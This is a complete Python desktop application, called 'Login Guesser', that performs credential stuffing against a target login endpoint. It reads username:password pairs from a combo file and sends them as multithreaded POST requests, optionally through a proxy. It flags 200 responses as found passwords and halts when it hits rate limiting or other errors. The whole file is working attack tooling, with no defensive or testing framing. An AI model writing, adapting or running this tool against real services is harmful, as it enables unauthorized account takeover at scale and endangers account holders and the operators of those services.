import tkinter as tk
from tkinter import ttk, filedialog, messagebox, scrolledtext
import requests
import threading
import queue
import time
import datetime

DEFAULT_HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) LoginGuesser/Final",
    "Content-Type": "application/json",
    "Accept": "application/json, text/plain, */*"
}

class UltimateGuesserApp(tk.Tk):
    def __init__(self):
        super().__init__()

        self.title("Login Guesser - Live Status Edition")
        self.geometry("900x750") 
        self.resizable(True, True)
        
        style = ttk.Style()
        try:
            style.theme_use('clam')
        except:
            pass
            
        style.configure("Bold.TLabel", font=("Segoe UI", 9, "bold"))
        style.configure("Dash.TLabel", font=("Consolas", 11), foreground="#004085")
        style.configure("Code.TLabel", font=("Consolas", 12, "bold"))

        
        self.stop_event = threading.Event()
        self.log_queue = queue.Queue()
        self.credentials = []
        self.running = False
        
    
        self.stats = {
            "total": 0, 
            "attempts": 0, 
            "hits": 0, 
            "start_ts": 0
        }

        self._build_ui()
        self.after(100, self._ui_updater)

    def _build_ui(self):
        # MAIN PADDING
        main = ttk.Frame(self, padding=15)
        main.pack(fill="both", expand=True)

        # --- 1. CONFIGURATION ---
        top_frame = ttk.LabelFrame(main, text=" Target Configuration ", padding=10)
        top_frame.pack(fill="x", pady=5)

        # URL Input
        ttk.Label(top_frame, text="Target URL:", style="Bold.TLabel").grid(row=0, column=0, sticky="w")
        self.entry_url = ttk.Entry(top_frame, width=70)
        self.entry_url.grid(row=0, column=1, columnspan=2, padx=10, sticky="ew")
        
        # File Input
        ttk.Label(top_frame, text="Combo File:", style="Bold.TLabel").grid(row=1, column=0, sticky="w", pady=10)
        self.entry_file = ttk.Entry(top_frame, width=55)
        self.entry_file.grid(row=1, column=1, padx=10, sticky="ew")
        ttk.Button(top_frame, text="📂 Browse", command=self._browse_file).grid(row=1, column=2, sticky="ew")

        # --- 2. SETTINGS ---
        set_frame = ttk.LabelFrame(main, text=" Attack Settings ", padding=10)
        set_frame.pack(fill="x", pady=5)

        # Threads
        ttk.Label(set_frame, text="Threads:", style="Bold.TLabel").pack(side="left")
        self.spin_threads = ttk.Spinbox(set_frame, from_=1, to=100, width=5)
        self.spin_threads.set(5)
        self.spin_threads.pack(side="left", padx=5)

        # Delay
        ttk.Label(set_frame, text="Delay (s):", style="Bold.TLabel").pack(side="left", padx=(15, 5))
        self.entry_delay = ttk.Entry(set_frame, width=5)
        self.entry_delay.insert(0, "0.0")
        self.entry_delay.pack(side="left", padx=5)

        # Proxy
        ttk.Label(set_frame, text="Proxy:", style="Bold.TLabel").pack(side="left", padx=(15, 5))
        self.entry_proxy = ttk.Entry(set_frame, width=25)
        self.entry_proxy.pack(side="left", padx=5)
        ttk.Label(set_frame, text="(IP:Port)", foreground="gray", font=("Arial", 8)).pack(side="left")

        # --- 3. LIVE DASHBOARD ---
        dash_frame = ttk.LabelFrame(main, text=" Live Statistics ", padding=10)
        dash_frame.pack(fill="x", pady=5)

        # Timer Row
        t_frame = ttk.Frame(dash_frame)
        t_frame.pack(fill="x")
        
        self.lbl_elapsed = ttk.Label(t_frame, text="Elapsed: 00:00:00", style="Dash.TLabel")
        self.lbl_elapsed.pack(side="left", expand=True)
        
        self.lbl_eta = ttk.Label(t_frame, text="Remaining: --:--:--", style="Dash.TLabel")
        self.lbl_eta.pack(side="left", expand=True)
        
        self.lbl_speed = ttk.Label(t_frame, text="Speed: 0.0 req/s", style="Dash.TLabel")
        self.lbl_speed.pack(side="left", expand=True)

        # Status Label (Right aligned)
        self.lbl_status = ttk.Label(dash_frame, text="IDLE", font=("Arial", 10, "bold"), foreground="gray")
        self.lbl_status.pack(side="right", padx=10, pady=(5,0))

        # --- 4. RESULT BOX ---
        self.result_frame = tk.Frame(main, bg="#f8f9fa", bd=1, relief="solid")
        self.result_frame.pack(fill="x", pady=10, ipady=10)
        
        self.lbl_result = tk.Label(self.result_frame, text="READY TO START", bg="#f8f9fa", fg="#6c757d", font=("Segoe UI", 14, "bold"))
        self.lbl_result.pack()

        # --- 5. LOGS & CONTROLS ---
        self.progress = ttk.Progressbar(main, mode="determinate")
        self.progress.pack(fill="x", pady=(0, 5))

        log_frame = ttk.Frame(main)
        log_frame.pack(fill="both", expand=True)
        
        self.txt_log = scrolledtext.ScrolledText(log_frame, height=12, state="disabled", font=("Consolas", 9))
        self.txt_log.pack(fill="both", expand=True)
        
        # Log Colors
        self.txt_log.tag_config("HIT", foreground="green", background="#d4edda") # 200 OK
        self.txt_log.tag_config("FAIL", foreground="#856404") # 401 Unauthorized (Wrong Pass)
        self.txt_log.tag_config("ERR", foreground="red") # 403, 404, 500
        self.txt_log.tag_config("INFO", foreground="#495057")

        # Buttons
        btn_frame = ttk.Frame(main, padding=5)
        btn_frame.pack(fill="x")
        
        self.btn_start = ttk.Button(btn_frame, text="▶ START ATTACK", command=self._start)
        self.btn_start.pack(side="left", fill="x", expand=True, padx=2)
        
        self.btn_stop = ttk.Button(btn_frame, text="⏹ STOP", state="disabled", command=self._stop)
        self.btn_stop.pack(side="right", fill="x", expand=True, padx=2)

    # --- HELPERS ---
    def _browse_file(self):
        f = filedialog.askopenfilename(filetypes=[("Text Files", "*.txt")])
        if f:
            self.entry_file.delete(0, tk.END)
            self.entry_file.insert(0, f)

    def _format_time(self, seconds):
        if seconds < 0: return "00:00:00"
        return str(datetime.timedelta(seconds=int(seconds)))

    def _ui_updater(self):
        """Calculates Time, ETA, Speed and updates UI"""
        try:
            while True:
                msg, tag = self.log_queue.get_nowait()
                self.txt_log.config(state="normal")
                self.txt_log.insert(tk.END, f"[{time.strftime('%H:%M:%S')}] {msg}\n", tag)
                self.txt_log.see(tk.END)
                self.txt_log.config(state="disabled")
                self.log_queue.task_done()
        except queue.Empty:
            pass

        # Update Live Stats
        if self.running and self.stats['start_ts'] > 0:
            now = time.time()
            elapsed = now - self.stats['start_ts']
            self.lbl_elapsed.config(text=f"Elapsed: {self._format_time(elapsed)}")
            
            # Speed & ETA
            if elapsed > 0:
                speed = self.stats['attempts'] / elapsed
                self.lbl_speed.config(text=f"Speed: {speed:.1f} req/s")
                
                remaining = self.stats['total'] - self.stats['attempts']
                if speed > 0:
                    eta = remaining / speed
                    self.lbl_eta.config(text=f"Remaining: ~{self._format_time(eta)}")
                else:
                    self.lbl_eta.config(text="Remaining: --:--:--")

        # Progress Bar
        if self.stats['total'] > 0:
            pct = (self.stats['attempts'] / self.stats['total']) * 100
            self.progress["value"] = pct

        self.after(100, self._ui_updater)

    def _start(self):
        url = self.entry_url.get().strip()
        fpath = self.entry_file.get().strip()
        proxy_str = self.entry_proxy.get().strip()
        
        try:
            delay = float(self.entry_delay.get())
        except:
            messagebox.showerror("Error", "Delay must be a number.")
            return

        if not url or not fpath:
            messagebox.showerror("Error", "URL and File are required.")
            return

        proxies = {"http": proxy_str, "https": proxy_str} if proxy_str else None

        try:
            with open(fpath, 'r', errors='ignore') as f:
                self.credentials = [l.strip() for l in f if ":" in l]
        except Exception as e:
            messagebox.showerror("File Error", str(e))
            return

        if not self.credentials:
            messagebox.showerror("Error", "File is empty or invalid format.")
            return

        # --- AUTO CLEAN OUTPUT ---
        self.txt_log.config(state="normal")
        self.txt_log.delete(1.0, tk.END)
        self.txt_log.config(state="disabled")

        # Reset State
        self.stats = {"total": len(self.credentials), "attempts": 0, "hits": 0, "start_ts": time.time()}
        self.running = True
        self.stop_event.clear()
        
        # Reset Visuals
        self.result_frame.config(bg="#f8f9fa")
        self.lbl_result.config(text="SCANNING...", bg="#f8f9fa", fg="#007bff")
        self.lbl_status.config(text="RUNNING", foreground="green")
        self.btn_start.config(state="disabled")
        self.btn_stop.config(state="normal")
        
        # Start Threads
        threading.Thread(target=self._manager, args=(url, proxies, delay), daemon=True).start()

    def _stop(self):
        self.stop_event.set()
        self.running = False
        self.lbl_status.config(text="STOPPED", foreground="red")
        self.btn_start.config(state="normal")
        self.btn_stop.config(state="disabled")
        self.log_queue.put(("Stopped by user.", "INFO"))

    def _emergency_stop(self, reason):
        """Stops on critical error"""
        self.stop_event.set()
        self.running = False
        self.lbl_status.config(text="HALTED", foreground="red")
        self.result_frame.config(bg="#dc3545")
        self.lbl_result.config(text=f"⛔ STOPPED: {reason}", bg="#dc3545", fg="white")
        self.log_queue.put((f"EMERGENCY STOP: {reason}", "ERR"))
        self.after(0, lambda: self.btn_start.config(state="normal"))
        self.after(0, lambda: self.btn_stop.config(state="disabled"))

    def _manager(self, url, proxies, delay):
        q = queue.Queue()
        for c in self.credentials:
            q.put(c)
            
        threads = []
        for _ in range(int(self.spin_threads.get())):
            t = threading.Thread(target=self._worker, args=(q, url, proxies, delay))
            t.start()
            threads.append(t)
            
        q.join()
        
        # Final cleanup
        self.running = False
        if not self.stop_event.is_set():
            self.lbl_status.config(text="FINISHED", foreground="blue")
            if self.stats['hits'] == 0:
                self.lbl_result.config(text="FINISHED - NO PASSWORD FOUND", fg="orange")
        
        self.after(0, lambda: self.btn_start.config(state="normal"))
        self.after(0, lambda: self.btn_stop.config(state="disabled"))

    def _worker(self, q, url, proxies, delay):
        while not self.stop_event.is_set():
            try:
                cred = q.get(timeout=1)
                u, p = cred.split(":", 1)
                
                if delay > 0:
                    time.sleep(delay)

                try:
                    resp = requests.post(url, json={"username": u, "password": p}, 
                                       headers=DEFAULT_HEADERS, proxies=proxies, timeout=10)
                    
                    status = resp.status_code
                    
                    # --- LOGGING EACH REQUEST ---
                    if status == 200:
                        tag = "HIT"
                        msg = f"[{status}] SUCCESS: {u}:{p}"
                    elif status == 401:
                        tag = "FAIL"
                        msg = f"[{status}] Failed: {u}:{p}"
                    else:
                        tag = "ERR"
                        msg = f"[{status}] Error: {u}:{p}"
                        
                    self.log_queue.put((msg, tag))

                    # --- AUTO-STOP LOGIC ---
                    if status == 200:
                         # Anti-False Positive (HTML check)
                        if "text/html" in resp.headers.get("Content-Type", "").lower():
                            self.after(0, lambda: self._emergency_stop("Received HTML (Not API)"))
                            return

                        self.stats['hits'] += 1
                        self.after(0, lambda c=cred: self._success_found(c))
                        self.stop_event.set()
                        return

                    # Stop on critical errors (403, 404, etc) but ignore 401
                    if status >= 400 and status != 401:
                        reason = f"Error {status}"
                        if status == 403: reason = "403 Forbidden"
                        if status == 404: reason = "404 Not Found"
                        if status == 429: reason = "429 Rate Limited"
                        
                        self.after(0, lambda r=reason: self._emergency_stop(r))
                        return

                except Exception as e:
                    pass 

                self.stats['attempts'] += 1
                q.task_done()
            except queue.Empty:
                break

    def _success_found(self, cred):
        self.result_frame.config(bg="#d4edda")
        self.lbl_result.config(text=f"✅ FOUND: {cred}", bg="#d4edda", fg="#155724")
        messagebox.showinfo("Success", f"Password Found: {cred}")

if __name__ == "__main__":
    app = UltimateGuesserApp()
    app.mainloop()